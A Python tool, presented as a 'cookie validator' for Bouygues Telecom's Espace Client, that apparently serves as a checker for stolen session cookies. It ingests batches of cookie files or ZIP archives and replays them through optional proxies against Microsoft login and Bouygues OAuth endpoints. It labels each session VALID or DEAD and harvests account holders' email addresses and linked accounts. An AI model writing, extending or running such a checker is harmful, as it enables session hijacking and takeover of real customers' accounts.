#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Bouygues Telecom Cookie Validator Engine
Validates session cookies for www.bouyguestelecom.fr (Espace Client).
"""
from __future__ import annotations

import base64
import hashlib
import io
import json
import logging
import os
import re
import secrets
import zipfile
from pathlib import Path
from typing import Any
from urllib.parse import parse_qs, unquote, urlencode, urlparse

import requests

UA = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36"
)

BT_OAUTH_AUTHORITY = "https://oauth2.bouyguestelecom.fr/"
BT_CLIENT_ID = "a360.bouyguestelecom.fr"
BT_REDIRECT_URI = "https://www.bouyguestelecom.fr/mon-compte/all"
BT_BYTEL_API = "https://api.bytel.bouyguestelecom.fr/v1/clients/"

RELEVANT_DOMAINS = [
    "login.live.com",
    ".login.live.com",
    "login.microsoftonline.com",
    ".login.microsoftonline.com",
    ".live.com",
    "live.com",
    ".microsoft.com",
    "microsoft.com",
    "outlook.live.com",
    "oauth2.bouyguestelecom.fr",
    ".bouyguestelecom.fr",
    "www.bouyguestelecom.fr",
]

KEY_MS_COOKIES = [
    "WLSSC", "MSPAuth", "MSPProf", "ANON", "PPLState",
    "__Host-MSAAUTHP", "JSHP", "MSPCID", "rtFa",
]

log = logging.getLogger("bouygues_engine")

EMAIL_RE = re.compile(r"[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}", re.I)
LINKED_ACCOUNT_PATTERNS = [
    re.compile(r"linked\s+account\s*[:\·\.]\s*(" + EMAIL_RE.pattern + r")", re.I),
    re.compile(r"compte\s+li[ée]\s*[:\·\.]\s*(" + EMAIL_RE.pattern + r")", re.I),
    re.compile(r'"linkedAccount"\s*:\s*"(' + EMAIL_RE.pattern + r')"', re.I),
    re.compile(r'"linked_account"\s*:\s*"(' + EMAIL_RE.pattern + r')"', re.I),
    re.compile(r'"alternateEmail"\s*:\s*"(' + EMAIL_RE.pattern + r')"', re.I),
    re.compile(r'"alias"\s*:\s*"(' + EMAIL_RE.pattern + r')"', re.I),
]


class BtError(Exception):
    pass


class CookieFormatError(BtError):
    pass


def parse_json_cookies(text: str) -> list[dict]:
    obj = json.loads(text)
    if isinstance(obj, list):
        valid = [c for c in obj if isinstance(c, dict) and "name" in c and "value" in c]
        if valid:
            return valid
    if isinstance(obj, dict):
        return [{"name": k, "value": str(v), "domain": ""} for k, v in obj.items()]
    raise CookieFormatError("unrecognized JSON cookie structure")


def parse_netscape(text: str) -> list[dict]:
    cookies = []
    for line in text.splitlines():
        line = line.strip()
        if not line or line.startswith("#"):
            continue
        parts = line.split("\t")
        if len(parts) >= 7:
            cookies.append({
                "domain": parts[0],
                "path": parts[2],
                "secure": parts[3].upper() == "TRUE",
                "expiration": parts[4],
                "name": parts[5],
                "value": parts[6],
            })
    return cookies


def parse_header_string(text: str) -> list[dict]:
    cookies = []
    for chunk in text.replace("\n", ";").split(";"):
        if "=" in chunk:
            k, v = chunk.split("=", 1)
            k, v = k.strip(), v.strip().strip('"')
            if k:
                cookies.append({"name": k, "value": v, "domain": ""})
    return cookies


def _parse_any(text: str) -> list[dict]:
    t = text.strip()
    if not t:
        raise CookieFormatError("empty cookie data")
    if t.startswith(("[", "{")):
        return parse_json_cookies(t)
    if "\t" in t or t.lstrip().startswith("# Netscape"):
        c = parse_netscape(t)
        if c:
            return c
    c = parse_header_string(t)
    if c:
        return c
    raise CookieFormatError("could not detect cookie format")


def parse_cookies_text(text: str) -> list[dict]:
    return _parse_any(text)


def load_cookies(path: str) -> list[dict]:
    p = Path(path)
    if not p.exists():
        raise FileNotFoundError(f"cookie file not found: {path}")
    if p.suffix.lower() == ".zip":
        with zipfile.ZipFile(p) as zf:
            for name in sorted(zf.namelist()):
                if name.endswith("/") or "__MACOSX" in name:
                    continue
                try:
                    text = zf.read(name).decode("utf-8", errors="ignore")
                    return _parse_any(text)
                except Exception:
                    continue
        raise CookieFormatError(f"no parseable cookies in zip: {path}")
    return _parse_any(p.read_text(encoding="utf-8", errors="ignore"))


def load_cookies_from_bytes(data: bytes, filename: str = "cookies") -> list[dict]:
    lower = filename.lower()
    if lower.endswith(".zip"):
        with zipfile.ZipFile(io.BytesIO(data)) as zf:
            for name in sorted(zf.namelist()):
                if name.endswith("/") or "__MACOSX" in name:
                    continue
                try:
                    text = zf.read(name).decode("utf-8", errors="ignore")
                    return _parse_any(text)
                except Exception:
                    continue
        raise CookieFormatError(f"no parseable cookies in zip: {filename}")
    return _parse_any(data.decode("utf-8", errors="ignore"))


def iter_cookie_files_from_bytes(data: bytes, filename: str) -> list[tuple[str, list[dict]]]:
    """Return [(label, cookies), ...] for batch validation."""
    lower = filename.lower()
    if lower.endswith(".zip"):
        out: list[tuple[str, list[dict]]] = []
        with zipfile.ZipFile(io.BytesIO(data)) as zf:
            for name in sorted(zf.namelist()):
                if name.endswith("/") or "__MACOSX" in name:
                    continue
                if not name.lower().endswith((".json", ".txt")):
                    continue
                try:
                    text = zf.read(name).decode("utf-8", errors="ignore")
                    cookies = _parse_any(text)
                    if cookies:
                        out.append((Path(name).name, cookies))
                except Exception as exc:
                    log.debug("skip %s: %s", name, exc)
        if out:
            return out
        raise CookieFormatError("no cookie files found in archive")
    cookies = load_cookies_from_bytes(data, filename)
    return [(filename, cookies)]


def filter_relevant_cookies(cookies: list[dict]) -> tuple[list[dict], list[dict]]:
    relevant, irrelevant = [], []
    for c in cookies:
        dom = c.get("domain", "").lower()
        if any(dom == rd or dom.endswith(rd) or rd.endswith(dom) for rd in RELEVANT_DOMAINS):
            relevant.append(c)
        else:
            irrelevant.append(c)
    return relevant, irrelevant


def _is_valid_email(email: str) -> bool:
    email = email.strip()
    if not email or len(email) > 120:
        return False
    if any(ch in email for ch in ("|", "$", " ", "\n", "\t")):
        return False
    if "@" not in email:
        return False
    local, _, domain = email.partition("@")
    return bool(local and domain and "." in domain)


def _emails_from_value(value: str) -> list[str]:
    text = unquote(value or "")
    return [m for m in EMAIL_RE.findall(text) if _is_valid_email(m)]


def _unique_emails(emails: list[str]) -> list[str]:
    out: list[str] = []
    seen: set[str] = set()
    for email in emails:
        key = email.lower()
        if key not in seen:
            seen.add(key)
            out.append(email)
    return out


def _email_from_jsh(value: str) -> str | None:
    parts = unquote(value or "").split("$")
    if len(parts) > 1 and _is_valid_email(parts[1]):
        return parts[1]
    return None


def _email_from_msppre(value: str) -> str | None:
    parts = unquote(value or "").split("|")
    if parts and _is_valid_email(parts[0]):
        return parts[0]
    return None


def collect_emails_from_cookies(cookies: list[dict]) -> list[str]:
    found: list[str] = []

    def add(email: str | None) -> None:
        if email and _is_valid_email(email):
            found.append(email)

    for c in cookies:
        if c.get("name") == "JSH":
            add(_email_from_jsh(c.get("value", "")))
    for c in cookies:
        if c.get("name") == "MSPPre":
            add(_email_from_msppre(c.get("value", "")))
    for c in cookies:
        if c.get("name") in ("JSHP", "MSPCID", "WLSSC", "MSPAuth"):
            for email in _emails_from_value(c.get("value", "")):
                add(email)
    for c in cookies:
        for email in _emails_from_value(c.get("value", "")):
            add(email)
    return _unique_emails(found)


def extract_linked_account_from_page(text: str) -> str | None:
    for pattern in LINKED_ACCOUNT_PATTERNS:
        match = pattern.search(text)
        if match:
            email = match.group(1)
            if _is_valid_email(email):
                return email
    return None


def extract_emails_from_page(text: str) -> list[str]:
    linked = extract_linked_account_from_page(text)
    emails = [m for m in EMAIL_RE.findall(text or "") if _is_valid_email(m)]
    if linked:
        emails.insert(0, linked)
    return _unique_emails(emails)


def build_account_info(
    cookie_emails: list[str],
    page_emails: list[str] | None = None,
    linked_account: str | None = None,
) -> dict[str, str | None]:
    merged = _unique_emails((cookie_emails or []) + (page_emails or []))
    email = merged[0] if merged else None
    linked = linked_account
    if linked and email and linked.lower() == email.lower():
        linked = None
    if not linked and len(merged) > 1:
        linked = merged[1]
    return {"email": email, "linked_account": linked}


def extract_email_from_cookies(cookies: list[dict]) -> str | None:
    emails = collect_emails_from_cookies(cookies)
    return emails[0] if emails else None


def format_account_lines(result: dict[str, Any]) -> list[str]:
    lines: list[str] = []
    if result.get("email"):
        lines.append(f"Email address: {result['email']}")
    if result.get("linked_account"):
        lines.append(f"· Linked account: {result['linked_account']}")
    return lines


def cookies_to_session(cookies: list[dict]) -> requests.Session:
    s = requests.Session()
    s.headers.update({
        "User-Agent": UA,
        "Accept-Language": "fr-FR,fr;q=0.9,en-US;q=0.8,en;q=0.7",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    })
    for c in cookies:
        name = c.get("name", "")
        value = c.get("value", "")
        domain = c.get("domain", "")
        path = c.get("path", "/")
        secure = c.get("secure", True)
        if not name or not value:
            continue
        try:
            s.cookies.set(name, value, domain=domain, path=path, secure=secure)
        except Exception as exc:
            log.debug("skip cookie %s: %s", name, exc)
    return s


def _generate_pkce() -> tuple[str, str]:
    verifier = secrets.token_urlsafe(64)
    digest = hashlib.sha256(verifier.encode("ascii")).digest()
    challenge = base64.urlsafe_b64encode(digest).rstrip(b"=").decode("ascii")
    return verifier, challenge


def validate_microsoft_session(s: requests.Session) -> dict[str, Any]:
    check_urls = [
        {"name": "ms_live_session", "url": "https://login.live.com/oauth20_remoteconnect.srf"},
        {"name": "ms_profile", "url": "https://login.live.com/Me.srf"},
    ]
    results = {}
    for check in check_urls:
        name = check["name"]
        try:
            r = s.get(check["url"], allow_redirects=True, timeout=20)
            results[name] = {
                "status": r.status_code,
                "final_url": r.url,
                "content_length": len(r.text),
            }
            if "login" in r.url.lower() and r.status_code == 200 and "signin" in r.text.lower()[:5000]:
                results[name]["alive"] = False
                results[name]["detail"] = "redirected to login page"
            elif r.status_code == 200 and len(r.text) > 500:
                results[name]["alive"] = True
                results[name]["detail"] = "session active"
                results[name]["emails"] = extract_emails_from_page(r.text)
            elif r.status_code in (401, 403):
                results[name]["alive"] = False
                results[name]["detail"] = f"auth error {r.status_code}"
            else:
                results[name]["alive"] = None
                results[name]["detail"] = f"ambiguous (status={r.status_code})"
        except requests.RequestException as exc:
            results[name] = {"alive": None, "error": str(exc)}

    alive_any = any(r.get("alive") for r in results.values())
    dead_any = any(r.get("alive") is False for r in results.values())
    if alive_any:
        ms_status = "alive"
    elif dead_any:
        ms_status = "dead"
    else:
        ms_status = "unknown"
    return {"status": ms_status, "checks": results}


def validate_bouygues_oauth(s: requests.Session) -> dict[str, Any]:
    verifier, challenge = _generate_pkce()
    state = os.urandom(16).hex()
    params = {
        "client_id": BT_CLIENT_ID,
        "redirect_uri": BT_REDIRECT_URI,
        "response_type": "code",
        "scope": "openid profile email",
        "state": state,
        "code_challenge": challenge,
        "code_challenge_method": "S256",
    }
    auth_url = BT_OAUTH_AUTHORITY + "authorize?" + urlencode(params)
    result: dict[str, Any] = {"auth_url_started": auth_url[:80] + "..."}
    try:
        r = s.get(auth_url, allow_redirects=True, timeout=30)
        result["final_url"] = r.url
        result["final_status"] = r.status_code
        result["redirect_chain"] = [resp.url for resp in r.history] + [r.url]
        qs = parse_qs(urlparse(r.url).query)
        if "code" in qs:
            result["got_auth_code"] = True
            result["auth_code"] = qs["code"][0][:20] + "..."
            result["oauth_success"] = True
        elif "error" in qs:
            result["got_auth_code"] = False
            result["oauth_error"] = qs["error"][0]
            result["oauth_success"] = False
            if "error_description" in qs:
                result["oauth_error_desc"] = qs["error_description"][0][:200]
        elif r.url.startswith(BT_REDIRECT_URI) or r.url.startswith("https://www.bouyguestelecom.fr"):
            result["got_auth_code"] = False
            result["oauth_success"] = None
            result["detail"] = "redirected to Bouygues but no code in URL"
        elif "login" in r.url.lower() or "signin" in r.url.lower():
            result["got_auth_code"] = False
            result["oauth_success"] = False
            result["detail"] = "redirected to login page - session invalid or expired"
        else:
            result["got_auth_code"] = False
            result["oauth_success"] = None
            result["detail"] = "ended at unexpected URL"
        if r.status_code == 200:
            page_text = r.text[:50000]
            result["page_emails"] = extract_emails_from_page(page_text)
            linked = extract_linked_account_from_page(page_text)
            if linked:
                result["linked_account"] = linked
            is_cas_login = "/cas/login" in r.url
            has_dashboard_content = any(
                token in page_text for token in ("Mon Bouygues", "Espace Client", "Mes factures", "Mes contrats")
            )
            if has_dashboard_content and not is_cas_login:
                result["reached_dashboard"] = True
            if is_cas_login:
                result["reached_cas_bridge"] = True
    except requests.RequestException as exc:
        result["oauth_success"] = False
        result["error"] = str(exc)
    return result


def full_validate_cookies(
    cookies: list[dict],
    label: str = "cookies",
    proxy: str | None = None,
) -> dict[str, Any]:
    result: dict[str, Any] = {"file": label, "total_cookies": len(cookies)}
    relevant, irrelevant = filter_relevant_cookies(cookies)
    result["relevant_cookies"] = len(relevant)
    result["irrelevant_cookies"] = len(irrelevant)
    result["irrelevant_domains"] = sorted(set(c.get("domain", "") for c in irrelevant))

    cookie_names = {c["name"] for c in relevant}
    result["key_cookies_found"] = [k for k in KEY_MS_COOKIES if k in cookie_names]
    result["key_cookies_missing"] = [k for k in KEY_MS_COOKIES if k not in cookie_names]

    cookie_emails = collect_emails_from_cookies(relevant)

    s = cookies_to_session(relevant)
    if proxy:
        s.proxies = {"http": proxy, "https": proxy}
        result["proxy"] = proxy

    ms_result = validate_microsoft_session(s)
    result["microsoft_session"] = ms_result
    bt_result = validate_bouygues_oauth(s)
    result["bouygues_oauth"] = bt_result

    page_emails: list[str] = []
    for check in ms_result.get("checks", {}).values():
        page_emails.extend(check.get("emails", []))
    page_emails.extend(bt_result.get("page_emails", []))
    account_info = build_account_info(
        cookie_emails,
        page_emails,
        bt_result.get("linked_account"),
    )
    if account_info.get("email"):
        result["email"] = account_info["email"]
    if account_info.get("linked_account"):
        result["linked_account"] = account_info["linked_account"]

    ms_alive = ms_result.get("status") == "alive"
    oauth_ok = bt_result.get("oauth_success") is True
    got_code = bt_result.get("got_auth_code") is True
    reached_dash = bt_result.get("reached_dashboard") is True
    reached_cas = bt_result.get("reached_cas_bridge") is True

    if oauth_ok or got_code:
        result["valid"] = True
        result["verdict"] = "VALID - OAuth code obtained, session can access Bouygues"
    elif reached_dash:
        result["valid"] = True
        result["verdict"] = "VALID - Reached Bouygues Espace Client dashboard"
    elif ms_alive and reached_cas:
        result["valid"] = True
        result["verdict"] = "VALID - MS session alive, reached Bouygues CAS bridge"
    elif ms_alive:
        result["valid"] = True
        result["verdict"] = "VALID - Microsoft session alive (can authenticate to Bouygues)"
    elif ms_result.get("status") == "dead":
        result["valid"] = False
        result["verdict"] = "DEAD - Microsoft session expired, cannot access Bouygues"
    else:
        result["valid"] = False
        result["verdict"] = "UNKNOWN - Could not determine session status"
    return result


def full_validate(cookie_file: str, proxy: str | None = None) -> dict[str, Any]:
    try:
        cookies = load_cookies(cookie_file)
    except Exception as exc:
        return {
            "file": os.path.basename(cookie_file),
            "valid": False,
            "error": f"parse error: {exc}",
        }
    return full_validate_cookies(cookies, os.path.basename(cookie_file), proxy)


def full_validate_bytes(data: bytes, filename: str, proxy: str | None = None) -> dict[str, Any]:
    try:
        cookies = load_cookies_from_bytes(data, filename)
    except Exception as exc:
        return {"file": filename, "valid": False, "error": f"parse error: {exc}"}
    return full_validate_cookies(cookies, filename, proxy)


def format_result_text(result: dict[str, Any]) -> str:
    lines = [
        f"File: {result.get('file', 'unknown')}",
        f"Verdict: {result.get('verdict', result.get('error', 'N/A'))}",
    ]
    lines.extend(format_account_lines(result))
    lines.append(
        f"Cookies: {result.get('relevant_cookies', 0)} relevant / {result.get('total_cookies', 0)} total"
    )
    found = result.get("key_cookies_found") or []
    missing = result.get("key_cookies_missing") or []
    if found:
        lines.append(f"Key cookies: {', '.join(found)}")
    if missing:
        lines.append(f"Missing keys: {', '.join(missing[:6])}{'...' if len(missing) > 6 else ''}")
    ms = result.get("microsoft_session", {})
    lines.append(f"MS session: {ms.get('status', 'unknown')}")
    bt = result.get("bouygues_oauth", {})
    if bt.get("oauth_error"):
        lines.append(f"OAuth error: {bt['oauth_error']}")
    if bt.get("detail"):
        lines.append(f"Detail: {bt['detail']}")
    if bt.get("reached_dashboard"):
        lines.append("Dashboard: reached")
    if bt.get("reached_cas_bridge"):
        lines.append("CAS bridge: reached")
    return "\n".join(lines)
